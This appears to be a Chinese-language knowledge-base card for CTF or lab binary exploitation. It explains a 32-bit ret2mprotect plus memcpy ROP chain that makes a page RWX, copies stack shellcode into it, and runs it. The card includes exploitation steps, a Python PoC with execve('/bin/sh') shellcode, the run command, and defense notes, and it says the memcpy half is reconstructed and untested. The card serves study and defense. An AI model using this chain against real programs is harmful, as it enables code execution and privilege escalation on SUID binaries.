---
id: binary-pwn-rop-i386-ret2mprotect-memcpy-stack-shellcode
title: ret2mprotect + ret2memcpy：32 位 NX 程序无 system 时把固定地址页改 RWX，用 memcpy 把栈上 shellcode 拷入后跳转
type: scenario
domain: binary
path: binary/pwn/rop
technique: i386-ret2mprotect-memcpy-stack-shellcode
tags:
- pwn
- rop
- i386
- nx
- mprotect
- memcpy
- shellcode
- ret2mprotect
- stack-overflow
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1428
  verified_at: '2026-12-20T14:34:29+08:00'
  notes: 已对照原文与截图核对：checksec(CANARY/FORTIFY/PIE/RELRO disabled, NX ENABLED)、p system 报无符号、p mprotect=0x80523e0、p memcpy=0x8051500、vmmap 0x080ca000 由 rw-p 变 rwxp、ropgadget pop3ret=0x8048882、EIP offset 44 均与原文一致；原文仅展示 mprotect 段 exp，memcpy 段为按正文重组的等价 PoC（卡中已注明）。未实机复现。
url: /docs/binary/pwn/rop/binary-pwn-rop-i386-ret2mprotect-memcpy-stack-shellcode/
draft: false
kb_aliases:
- ret2mprotect memcpy
- mprotect 改 RWX 后 memcpy 拷 shellcode
- mprotect + memcpy 两段式 NX 绕过
- 无 system 的 ret2shellcode
- i386 mprotect pop3ret memcpy
---

## 一句话结论

32 位非 PIE 程序 NX 开启、没有 `system`（`p system` 报无符号，无法直接 system("/bin/sh")）但存在可覆盖 EIP 的栈溢出（gets，偏移 44）且无 ASLR 时：先用 ROP 调 `mprotect(页对齐地址, 0x1000, 7)` 把某段可写页改成 RWX，`pop3ret` 清掉 3 个参数后调 `memcpy(该页, 栈上 shellcode 地址, 长度)` 把溢出输入里已经带上的 shellcode 拷进 RWX 页，再用一个 `pop3ret` 清参、ret 到该页地址执行 shellcode。

## 原理

- **checksec 决定路线**：`CANARY disabled / FORTIFY disabled / NX ENABLED / PIE disabled / RELRO disabled`——无 canary，`gets` 栈溢出 44 字节即可控制 EIP；NX 让栈上的 shellcode 不能直接执行；`p system` 报无符号（No symbol table is loaded），无法用 system("/bin/sh")，ret2libc/system 走不通。
- **mprotect 改 RWX**：`int mprotect(void *addr, size_t len, int prot)`，addr 需页对齐，`prot=7`（PROT_READ|PROT_WRITE|PROT_EXEC）。`vmmap` 里二进制 `.data` 之后有一段页对齐可写区（如 `0x080ca000-0x080cb000 rw-p`），把 `0x080ca000` 页改成 RWX。
- **cdecl 调 3 参函数要清栈**：直接 `ret` 进 `mprotect` 时，栈布局是 `[mprotect][ret_after][arg0][arg1][arg2]`；`mprotect` 返回后栈顶还压着 3 个参数，需 `ret` 到 `pop3ret` gadget（如 `0x8048882: pop; pop; pop; ret`）把它们弹掉，再 `ret` 到链上的下一项。
- **memcpy 搬运壳**：shellcode 已经随 `gets` 输入落在栈缓冲里（无 ASLR，栈地址可硬编码或 gdb 查得），用 `memcpy(0x080ca000, stack_shellcode_addr, len)` 把它拷到 RWX 页；返回后同样经 `pop3ret` 清 3 参，ret 的下一格填 `0x080ca000` 即跳入 shellcode。
- **为什么不用 read 二段**：与 ret2mprotect+read 的常见写法相比，这里 shellcode 已在同一输入里，省去二次读入，直接 memcpy 即可。
- **交互 shell**：`(python exp.py; cat) | ./target`，管道喂 payload 后保留 `cat` 保持 stdin 打开。

## 触发条件

- 32 位 Linux ELF，`gets`/`strcpy` 等栈溢出可控制 EIP。
- NX 开启，PIE/canary 关闭（无 ASLR 使栈地址可硬编码；有 ASLR 则需先泄露栈地址）。
- 程序或所链 libc 中存在可调用的 `mprotect` 与 `memcpy`（PLT 即可）。
- 程序内无 `system` / `/bin/sh`，或 seccomp 等场景下需要自行执行 shellcode。

## 利用步骤

1. `checksec`；`p system`（无符号）、`p mprotect`、`p memcpy` 取地址（本例 0x80523e0、0x8051500）。
2. `pattern create 500` → 运行 → `pattern offset 0x41414641` → EIP 偏移 44。
3. `vmmap` 选页对齐可写页（如 0x080ca000）；`ropgadget` 找 `pop3ret`（如 0x8048882）。
4. 组装链：`A*44 + p32(mprotect) + p32(pop3ret) + p32(0x080ca000) + p32(0x1000) + p32(7) + p32(memcpy) + p32(pop3ret) + p32(0x080ca000) + p32(stack_shellcode_addr) + p32(len) + p32(0x080ca000) + shellcode`。
5. gdb 里喂 `python exp.py > input` 验证 `vmmap` 中该页变成 `rwxp`。
6. `(python exp.py; cat) | ./target` 拿 shell（SUID 环境下即 euid 为程序属主的 shell）。

## PoC

```python
import struct
def addr(x): return struct.pack("<I", x)

mprotect = 0x80523e0       # PLT
memcpy   = 0x8051500       # PLT
pop3ret  = 0x8048882       # pop; pop; pop; ret
page     = 0x080ca000      # 页对齐可写页（vmmap 确认 rw-p）
sc_stack = 0xbffff000      # 栈上 shellcode 地址（无 ASLR；示例值，需按实际 gdb 查得）
shellcode = b"\x31\xc0\x50\x68//sh\x68/bin\x89\xe3\x50\x53\x89\xe1\x99\xb0\x0b\xcd\x80"

payload  = b"A" * 44
payload += addr(mprotect) + addr(pop3ret) + addr(page) + addr(0x1000) + addr(7)
payload += addr(memcpy) + addr(pop3ret) + addr(page) + addr(sc_stack) + addr(len(shellcode))
payload += addr(page) + shellcode
print(payload)
```

```bash
(python exp.py; cat) | ./target
```

说明：原文仅展示 mprotect 一段的 exp（mprotect=0x80523e0、padding="A"*44、0x080ca000/0x1000/7）与最终运行命令 `(python /tmp/exp.py; cat) | ./level0`；memcpy 一段与 shellcode 地址为按正文（mprotect 后用 memcpy 搬入 shellcode）重组的等价 PoC，需按实际环境 gdb 确认。

## 变体与关联

- **同族 ret2mprotect**：[[binary-pwn-rop-i386-ret2mprotect-pop3-read-shellcode]]（mprotect 后 read(0,bss) 二段读 shellcode）、[[binary-pwn-rop-mprotect-bss-rwx-read-shellcode]]、[[binary-pwn-rop-bss-fake-stack-frame-ecx-indirect-jump-mprotect-shellcode]]、[[binary-pwn-rop-got-overwrite-mprotect-ret2csu-bss-shellcode]]、[[binary-pwn-rop-arm32-ret2mprotect-stack-rwx-blx-sp]]。
- **本卡差异**：用 `memcpy(页, 栈上 shellcode, len)` 替代 `read(0, 页, len)`——shellcode 已随溢出输入在栈上，无需二次读入。
- **关联**：[[binary-pwn-i386-setcontext-freehook-pivot-mprotect-shellcode]]、[[binary-pwn-stack-ret2shellcode-mprotect-bss-rwx-page]]。
- **边界**：有 ASLR 时需先泄露栈地址；无可写页或 mprotect/memcpy 都不可调用时改用 ret2csu/GOT 覆写等路线。

## 检测与防御

- 编译期：开启 PIE + ASLR、栈 canary、FORTIFY、Full RELRO，减少可写可执行页（W^X）。
- 运行时：`mprotect` 带 PROT_EXEC 的调用告警、RWX 页监控；seccomp 限制 mprotect/memcpy 类原语。
- 代码审计：替换 `gets` 为 `fgets`/带边界读取；对 SUID 程序做最小权限划分。
